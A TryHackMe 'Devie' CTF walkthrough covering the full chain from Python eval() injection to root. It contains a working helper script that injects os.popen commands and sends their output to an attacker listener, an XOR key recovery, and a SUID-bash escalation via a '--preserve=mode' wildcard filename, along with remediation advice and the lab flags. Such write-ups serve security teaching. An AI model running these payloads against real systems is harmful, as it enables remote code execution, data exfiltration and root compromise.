# TryHackMe Devie Walkthrough: From Python `eval()` to Root via Wildcard Injection

**A beginner-friendly, evidence-based CTF write-up covering reconnaissance, Python code injection, XOR/Base64 cryptanalysis, SSH access, and Linux privilege escalation.**

> **Spoiler alert:** This post includes all three TryHackMe flags and the full lab solution. These steps were performed only against my authorised TryHackMe Devie virtual machine. The IP addresses below were temporary lab addresses.

**Lab date:** 10 December 2026  
**Platform:** TryHackMe — Devie  
**Target:** `10.81.163.86`  
**AttackBox:** `10.81.89.1`

## Overview

In this room, a developer asked us to check the security of a maths web application. What looked like a simple calculator led to three connected vulnerabilities:

1. **Unsafe Python `eval()`** accepted user input and allowed server-side Python execution as `bruce`.
2. **Reversible XOR + Base64 password encoding** and an accessible encryption oracle revealed `gordon`'s password.
3. **Wildcard argument injection in a privileged backup script** caused a root-owned copy of a SUID-enabled Bash binary, producing a shell with effective root privileges.

The attack chain was: **Web app → Bruce → Gordon → Root**.

## 1. Reconnaissance: Find the attack surface

I started with Nmap:

```bash
nmap -sC -sV -Pn 10.81.163.86 -oN devie_initial.txt
nmap -p- -Pn --min-rate 1000 10.81.163.86 -oN devie_allports.txt
```

Only two TCP ports were open:

| Port | Service | Evidence |
| --- | --- | --- |
| 22 | SSH | OpenSSH 8.2p1 (Ubuntu) |
| 5000 | HTTP | Werkzeug 2.1.2 on Python 3.8.10 |

Port 5000 displayed a **Math Formulas** application with Quadratic Formula, Prime Numbers and Bisection Method calculators.

I inspected the HTML rather than guessing:

```bash
curl -s http://10.81.163.86:5000/ -o devie_home.html
grep -niE 'form|action=|method=|input|hidden|script|<!--' devie_home.html
```

I also tried a small directory wordlist:

```bash
gobuster dir -u http://10.81.163.86:5000/ \
  -w /usr/share/wordlists/dirb/common.txt -t 20
```

The wordlist returned no useful directories. But the HTML contained a much better clue:

```html
<a href="static/source.zip" download>here</a>
```

**Lesson:** Check visible links and page source. A source archive may reveal much more than automated enumeration.

## 2. Download and audit the source code

```bash
wget http://10.81.163.86:5000/static/source.zip -O source.zip
unzip -l source.zip
mkdir -p devie_source
unzip source.zip -d devie_source
find devie_source -type f
```

The archive contained `math/app.py`, `math/bisection.py`, `math/prime.py`, `math/quadratic.py`, and an HTML template.

To look for unsafe operations:

```bash
grep -RnE 'eval\(|exec\(|os\.system|subprocess|pickle|render_template_string' devie_source
```

This found `eval()` in `math/app.py`. The relevant code was:

```python
def bisect(xa, xb):
    added = xa + " + " + xb
    c = eval(added)
```

The Bisection Method parameters were declared as `StringField` values, so the user-provided text was inserted into a Python expression. Unlike converting input to a number, **`eval()` interprets it as Python code**. That is the central vulnerability.

## 3. Confirm the `eval()` vulnerability

First, a normal calculation returned HTTP 200:

```bash
curl -s -o /dev/null -w 'HTTP status: %{http_code}\n' \
  -X POST http://10.81.163.86:5000/ \
  --data-urlencode 'xa=1' --data-urlencode 'xb=2'
```

Next, I started an HTTP listener in a second AttackBox terminal:

```bash
python3 -m http.server 8000
```

Then I submitted a Python expression that asked the target to call back to my AttackBox:

```bash
curl -s -o /dev/null -w 'HTTP status: %{http_code}\n' \
  -X POST http://10.81.163.86:5000/ \
  --data-urlencode 'xa=1' \
  --data-urlencode "xb=2+(__import__('urllib.request',fromlist=['urlopen']).urlopen('http://10.81.89.1:8000/').status-200)"
```

The target returned **HTTP 500**, but my listener recorded:

```text
10.81.163.86 - - [10/Dec/2026 20:42:21] "GET / HTTP/1.1" 200 -
```

That callback proved the target evaluated our expression. The HTTP 500 happened later, when the calculator tried to convert the injected text with `int(xb)`. A 500 status alone would not prove execution; the server-side callback was the important evidence.

### Python helper: Repeat tests without retyping the payload

To avoid writing the long request repeatedly, I made **`devie_cmd.py`**. It sends a POST to the vulnerable Bisection Method form, runs a short command inside this lab, and forwards the result as URL-encoded text to the local HTTP listener. The full commented script is included with this write-up.

With the HTTP server still running:

```bash
python3 devie_cmd.py 'id; pwd; ls -la /home'
python3 devie_cmd.py 'ls -la /home/bruce'
```

The listener captured:

```text
uid=1000(bruce) gid=1000(bruce) groups=1000(bruce)
/home/bruce
```

The web process was running as **`bruce`**. In `/home/bruce`, I found `flag1.txt`, `note`, and `checklist`.

```bash
python3 devie_cmd.py 'cat /home/bruce/flag1.txt; cat /home/bruce/note'
```

**Flag 1: `THM{Car3ful_witH_3v@l}`**

The note from Gordon said that he had encoded his password using XOR followed by Base64. It provided this encoded string:

```text
NEUEDTIeN1MRDg5K
```

It also pointed to an encryption script in `/opt/`.

## 4. Move from Bruce to Gordon: An encryption oracle

I enumerated `/opt` and checked Bruce's sudo permission:

```bash
python3 devie_cmd.py 'ls -la /opt; sudo -n -l'
```

The interesting result was:

```text
(gordon) NOPASSWD: /usr/bin/python3 /opt/encrypt.py
```

Bruce could execute the encryption script **as Gordon**, without a password. The source of `/opt/encrypt.py` was not readable by Bruce, but the permitted program could still be used as an **encryption oracle**: give it known plaintext, observe its ciphertext.

I chose twelve uppercase `A` characters:

```bash
python3 devie_cmd.py "printf 'AAAAAAAAAAAA\n' | sudo -n -u gordon /usr/bin/python3 /opt/encrypt.py"
```

The script output was:

```text
Enter a password to encrypt: MjQxJDMyJCIzJDUq
```

Both the known ciphertext and Gordon's ciphertext decode from Base64 to 12 bytes. For a reused XOR key:

```text
ciphertext = plaintext XOR key
key = plaintext XOR ciphertext
```

I created **`xor_decode.py`**:

```python
import base64

known_plaintext = b"AAAAAAAAAAAA"
known_ciphertext = base64.b64decode("MjQxJDMyJCIzJDUq")
key = bytes(p ^ c for p, c in zip(known_plaintext, known_ciphertext))

stored_ciphertext = base64.b64decode("NEUEDTIeN1MRDg5K")
password = bytes(c ^ k for c, k in zip(stored_ciphertext, key))

print("XOR key:", key.decode())
print("Gordon password:", password.decode())
```

Running it produced:

```text
XOR key: supersecretk
Gordon password: G0th@mR0ckz!
```

**Lesson:** Base64 is encoding, not encryption. XOR with a reused, recoverable key is not suitable for protecting passwords.

## 5. SSH into Gordon's account and collect Flag 2

```bash
ssh gordon@10.81.163.86
# Enter the recovered lab password when prompted.
whoami
cat /home/gordon/flag2.txt
```

SSH login succeeded as `gordon`.

**Flag 2: `THM{X0R_XoR_XOr_xOr}`**

A practical note: earlier, I mistakenly pasted Python statements directly into Bash and received `syntax error`. For standalone Python statements, save them as `.py` and run `python3 filename.py`, or use a Python here-document.

## 6. Investigate Gordon's privilege escalation

Gordon had no sudo access:

```bash
sudo -l
# Sorry, user gordon may not run sudo...
```

However, two directories looked related:

```bash
ls -lah /home/gordon/reports
ls -lah /home/gordon/backups
stat -c '%n | %U:%G | %a | %y' \
  /home/gordon/reports/* /home/gordon/backups/*
```

The source reports were old, but the backup files were recently updated and belonged to `root:root`. That suggested a privileged backup job.

I inspected `/usr/bin/backup`:

```bash
cat /usr/bin/backup
```

Its complete logic was:

```bash
#!/bin/bash
cd /home/gordon/reports/
cp * /home/gordon/backups/
```

The critical mistake is **`cp *` in a directory controlled by another user**. The shell expands `*` into filenames. If one of those filenames starts with `--`, `cp` may interpret it as an *option*, not as a file. This is called **wildcard or argument injection**.

## 7. Confirm wildcard injection and obtain root

In this isolated CTF, I created a copy of Bash with its SUID mode enabled and a specially named file that makes `cp` preserve the mode:

```bash
cd /home/gordon/reports
cp /bin/bash ./rootbash
chmod 4755 ./rootbash
touch -- '--preserve=mode'
ls -l ./rootbash ./--preserve=mode
```

At first, the backup copy did not exist. Running `cp * /home/gordon/backups/` myself also failed because Gordon could not overwrite root-owned backup files. That was expected: **I needed the privileged backup job to run**.

After that job ran, the evidence changed:

```text
-rwsr-xr-x 1 root root 1.2M ... /home/gordon/backups/rootbash
```

The copied Bash binary was now owned by root and retained the **SUID** permission (`s`). Launching it with `-p` preserved its effective privileges:

```bash
/home/gordon/backups/rootbash -p
id
```

The result was:

```text
uid=1001(gordon) gid=1001(gordon) euid=0(root) groups=1001(gordon)
```

The effective user ID, **`euid=0(root)`**, is the key evidence. Even though the real UID remained Gordon's, the process was operating with root privileges.

```bash
cat /root/root.txt
```

**Flag 3: `THM{J0k3r$_Ar3_W1ld}`**

All three flags were recovered.

## Appendix: Complete Python HTTP callback helper

Below is the full `devie_cmd.py` used in the walkthrough. This sends one command at a time and writes the result to the AttackBox's HTTP server log. Use it only inside this authorised lab.

```python
#!/usr/bin/env python3
"""Devie TryHackMe lab-only HTTP callback command helper.

Start a listener first on the AttackBox:
    python3 -m http.server 8000

Then run this script in another AttackBox terminal:
    python3 devie_cmd.py 'id; pwd; ls -la /home'

The server receives short, URL-encoded command output in its request log.
The target often returns HTTP 500 after the callback; this is expected.
"""

import sys
import urllib.error
import urllib.parse
import urllib.request

TARGET_URL = "http://10.81.163.86:5000/"
CALLBACK_PREFIX = "http://10.81.89.1:8000/?out="


def main():
    if len(sys.argv) < 2:
        raise SystemExit("Usage: python3 devie_cmd.py 'id; pwd; ls -la /home'")

    # This is an intentionally vulnerable CTF application, not a general scanner.
    command = " ".join(sys.argv[1:]) + " 2>&1"
    expression = (
        "2+(__import__('urllib.request',fromlist=['urlopen']).urlopen("
        f"{CALLBACK_PREFIX!r}+"
        "__import__('urllib.parse',fromlist=['quote']).quote("
        f"__import__('os').popen({command!r}).read()"
        ")).status-200)"
    )
    data = urllib.parse.urlencode({"xa": "1", "xb": expression}).encode()

    try:
        with urllib.request.urlopen(TARGET_URL, data=data, timeout=15) as response:
            print("Target HTTP status:", response.status)
    except urllib.error.HTTPError as error:
        print("Target HTTP status:", error.code)
        print("HTTP 500 is expected when the app later casts the injected input to int.")
    except urllib.error.URLError as error:
        print("Connection error:", error.reason)


if __name__ == "__main__":
    main()
```

**How to run it:** Open one AttackBox terminal with `python3 -m http.server 8000`. In a second terminal run `python3 devie_cmd.py 'id'`. The script prints the target's HTTP status, while the command result appears as URL-encoded text after `?out=` in the HTTP server log. To decode the output locally:

```bash
python3 -c "from urllib.parse import unquote; print(unquote(input('Encoded output: ')))"
```

## Security findings and recommended fixes

| Finding | Why it mattered | Recommended remediation |
| --- | --- | --- |
| Python `eval()` on untrusted calculator input — **Critical** | Allowed code execution as the web-application user. | Never evaluate submitted Python code. Parse numbers with `float()` or `decimal.Decimal()`, validate allowed ranges, and perform arithmetic directly. |
| Public source ZIP in the web directory — **Medium** | Made the dangerous implementation easy to inspect. | Do not publish internal archives or source files in the web root. Review static assets during deployment. |
| Reused XOR + Base64 for passwords — **High** | A known-plaintext query exposed the key and decoded a stored password. | Store passwords using Argon2id, bcrypt, or scrypt with unique salts. Do not use reversible encoding for authentication passwords. |
| Broad access to an encryption utility under another user — **Medium (context-dependent)** | The sudo rule exposed an encryption oracle running as Gordon. | Remove unnecessary cross-user sudo privileges and avoid utilities that expose secrets through chosen input. |
| Root-run backup script using `cp *` — **Critical** | User-controlled filenames became command options, preserving a SUID binary as root. | Avoid privileged wildcard expansion over writable directories. Use carefully validated filenames, `--` to end option parsing, explicit fixed permissions, safe file handling, and least-privileged backup accounts. |

For the calculator, a safer approach is to convert input to numeric types before doing maths:

```python
from decimal import Decimal, InvalidOperation

def safe_midpoint(xa_text, xb_text):
    try:
        xa = Decimal(xa_text)
        xb = Decimal(xb_text)
    except InvalidOperation:
        raise ValueError("Enter valid numbers")
    return (xa + xb) / Decimal(2)
```

For backups, **adding `--` alone is not a complete security design**. The privileged job should not blindly trust a directory that a lower-privileged user controls. It should validate file types and names, ignore links where appropriate, write with explicit ownership and safe modes, and run with the minimum required permissions.

## What I learned

- Nmap identifies open services, but **reading source code** can expose the root cause of a bug.
- An HTTP 500 response does **not** rule out successful exploitation; the independent callback was the evidence of executed code.
- A program you cannot read can still leak information when you can **run it with chosen input**.
- Password encoding is not a substitute for password hashing.
- `sudo -l` and file ownership information help reveal privilege boundaries.
- Shell globbing is dangerous in privileged scripts when users can control filenames.
- Check `id` for **effective UID**, not only `whoami`.

## Final flags

| Flag | Value |
| --- | --- |
| First | `THM{Car3ful_witH_3v@l}` |
| Second | `THM{X0R_XoR_XOr_xOr}` |
| Root | `THM{J0k3r$_Ar3_W1ld}` |

## Evidence screenshots to include on Medium

1. Nmap output showing ports **22** and **5000**.
2. The HTML download link and `app.py` line containing **`eval(added)`**.
3. The listener callback plus `uid=1000(bruce)` (hide unrelated traffic).
4. The sudo rule, XOR decoding output and successful SSH login as Gordon.
5. `/usr/bin/backup`, the root-owned SUID `rootbash`, and `id` showing `euid=0(root)`.

**Conclusion:** Devie demonstrated how three small design mistakes can combine into a complete compromise: unsafe code execution, weak reversible credential protection, and dangerous privileged file operations. The most important takeaway is to verify trust boundaries at every stage—web input, user permissions, and automated maintenance scripts.

---

**Disclosure:** This is an educational write-up from an authorised TryHackMe lab. The code is configured for the private IPs used during this lab session, and should only be used in authorised training environments.
